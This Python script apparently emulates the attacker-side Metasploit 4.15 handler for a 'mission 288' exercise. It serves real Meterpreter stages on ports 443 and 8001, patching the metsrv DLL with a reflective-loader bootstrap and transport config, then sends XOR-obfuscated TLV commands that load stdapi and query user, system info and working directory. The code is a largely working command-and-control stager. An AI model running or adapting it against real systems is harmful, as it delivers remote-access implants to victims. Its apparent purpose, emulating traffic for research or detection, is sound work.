#!/usr/bin/env python3
"""Metasploit 4.15 (June 2017) handler wire-format emulator, attacker side of mission 288 (mode attack-msf4).

Follows the framework source at tag 4.15.0, not memory:
  lib/msf/core/payload/windows.rb            handle_intermediate_stage: [stage length].pack('V') before the stage
  lib/msf/core/payload/windows/meterpreter_loader.rb  asm_invoke_metsrv: the bootstrap patched over the DLL's DOS
                                             header ("MZ" = dec ebp; pop edx; call $+5; pop ebx; ...), then the config
  lib/msf/core/payload/python/reverse_tcp.rb handle_intermediate_stage: [stage length].pack('N') before the stage
  lib/rex/post/meterpreter/packet.rb         TLV encoding: [len, type].pack('NN') + value; a packet is a group TLV
                                             whose type is the packet type (0 request, 1 response); to_r prefixes a
                                             random XOR key packed 'N' and XORs the rest with the key packed 'V'
The DLLs and meterpreter.py are this image's metasploit-payloads files (newer than 2017): the emulator reproduces
the 2017 framing around them. Port 443 = windows/meterpreter/reverse_tcp, 8001 = python/meterpreter/reverse_tcp.
"""
import os, random, socket, struct, sys, threading, time

P = sys.argv[1]
STR, UINT, RAW, GROUP = 1 << 16, 1 << 17, 1 << 18, 1 << 30
METHOD, REQUEST_ID, RESULT = STR | 1, STR | 2, UINT | 4
LIBRARY_PATH, DATA, FLAGS = STR | 400, RAW | 26, UINT | 27
rnd = random.Random(2017)


def tlv(t, v):
    if t & STR == STR:
        v = v.encode() + b"\0"
    elif t & UINT == UINT:
        v = struct.pack(">I", v)
    return struct.pack(">II", len(v) + 8, t) + v


def packet(ptype, tlvs):
    raw = b"".join(tlvs)
    raw = struct.pack(">II", len(raw) + 8, ptype) + raw
    key = 0
    for i in range(4):
        key |= (rnd.randrange(254) + 1) << (8 * i)
    kv = struct.pack("<I", key)
    return struct.pack(">I", key) + bytes(b ^ kv[i % 4] for i, b in enumerate(raw))


def recv_packet(s):
    """read one XOR-obfuscated TLV packet sent by the client (best effort)"""
    s.settimeout(5)
    hdr = b""
    while len(hdr) < 12:
        d = s.recv(12 - len(hdr))
        if not d:
            return None
        hdr += d
    kv = hdr[3::-1]
    ln = struct.unpack(">I", bytes(hdr[4 + i] ^ kv[i % 4] for i in range(4)))[0]
    left = ln - 8
    while left > 0:
        d = s.recv(min(left, 65536))
        if not d:
            break
        left -= len(d)
    return ln


def x86_stage():
    dll = bytearray(open(os.path.join(P, "metsrv.x86.dll"), "rb").read())
    rdi_offset = 0x1A3C   # ReflectiveLoader offset placeholder (only the bootstrap's form matters on the wire)
    boot = (b"\x4d\x5a\xe8\x00\x00\x00\x00\x5b\x52\x45\x55\x89\xe5"
            + b"\x81\xc3" + struct.pack("<I", rdi_offset - 7) + b"\xff\xd3"
            + b"\x81\xc3" + struct.pack("<I", len(dll) - rdi_offset)
            + b"\x89\x3b\x53\x6a\x04\x50\xff\xd0")
    dll[0:len(boot)] = boot
    # Rex::Payloads::Meterpreter::Config#to_b (session part + one tcp transport), simplified
    uuid = bytes(rnd.randrange(256) for _ in range(16))
    cfg = struct.pack("<III", 0, 0x56A2B5F0, 604800) + uuid
    url = "tcp://victim:443".encode("utf-16-le").ljust(512 * 2, b"\0")
    cfg += url + struct.pack("<III", 300, 3600, 10) + b"\0" * 8
    return bytes(dll) + cfg


def session(s, kind):
    rid = lambda: "".join(str(rnd.randrange(10)) for _ in range(32))
    reqs = [packet(0, [tlv(METHOD, "core_machine_id"), tlv(REQUEST_ID, rid())]),
            packet(0, [tlv(METHOD, "core_enumextcmd"), tlv(STR | 10, "stdapi"), tlv(REQUEST_ID, rid())])]
    if kind == "win":
        lib = open(os.path.join(P, "ext_server_stdapi.x86.dll"), "rb").read()
        reqs.append(packet(0, [tlv(METHOD, "core_loadlib"), tlv(LIBRARY_PATH, "ext_server_stdapi.x86.dll"),
                               tlv(FLAGS, 3), tlv(DATA, lib), tlv(REQUEST_ID, rid())]))
    else:
        reqs.append(packet(0, [tlv(METHOD, "core_loadlib"), tlv(LIBRARY_PATH, "ext_server_stdapi.py"),
                               tlv(DATA, b"# stdapi extension source placeholder\n" * 200), tlv(REQUEST_ID, rid())]))
    reqs += [packet(0, [tlv(METHOD, "stdapi_sys_config_getuid"), tlv(REQUEST_ID, rid())]),
             packet(0, [tlv(METHOD, "stdapi_sys_config_sysinfo"), tlv(REQUEST_ID, rid())]),
             packet(0, [tlv(METHOD, "stdapi_fs_getwd"), tlv(REQUEST_ID, rid())])]
    for r in reqs:
        s.sendall(r)
        try:
            recv_packet(s)
        except OSError:
            pass
        time.sleep(0.3)


def serve(port, kind):
    ls = socket.socket()
    ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    ls.bind(("0.0.0.0", port))
    ls.listen(5)
    while True:
        c, _ = ls.accept()
        try:
            if kind == "win":
                stage = x86_stage()
                c.sendall(struct.pack("<I", len(stage)))   # conn.put([payload.length].pack('V'))
                c.sendall(stage)                            # conn.put(p)
            else:
                stage = open(os.path.join(P, "meterpreter.py"), "rb").read()
                c.sendall(struct.pack(">I", len(stage)))   # conn.put([payload.length].pack("N"))
                c.sendall(stage)
            time.sleep(1.5)                                 # Rex::ThreadSafe.sleep(1.5) before handling the stage
            session(c, kind)
        except OSError as e:
            print("conn error", e, flush=True)
        finally:
            c.close()


threading.Thread(target=serve, args=(443, "win"), daemon=True).start()
serve(8001, "py")
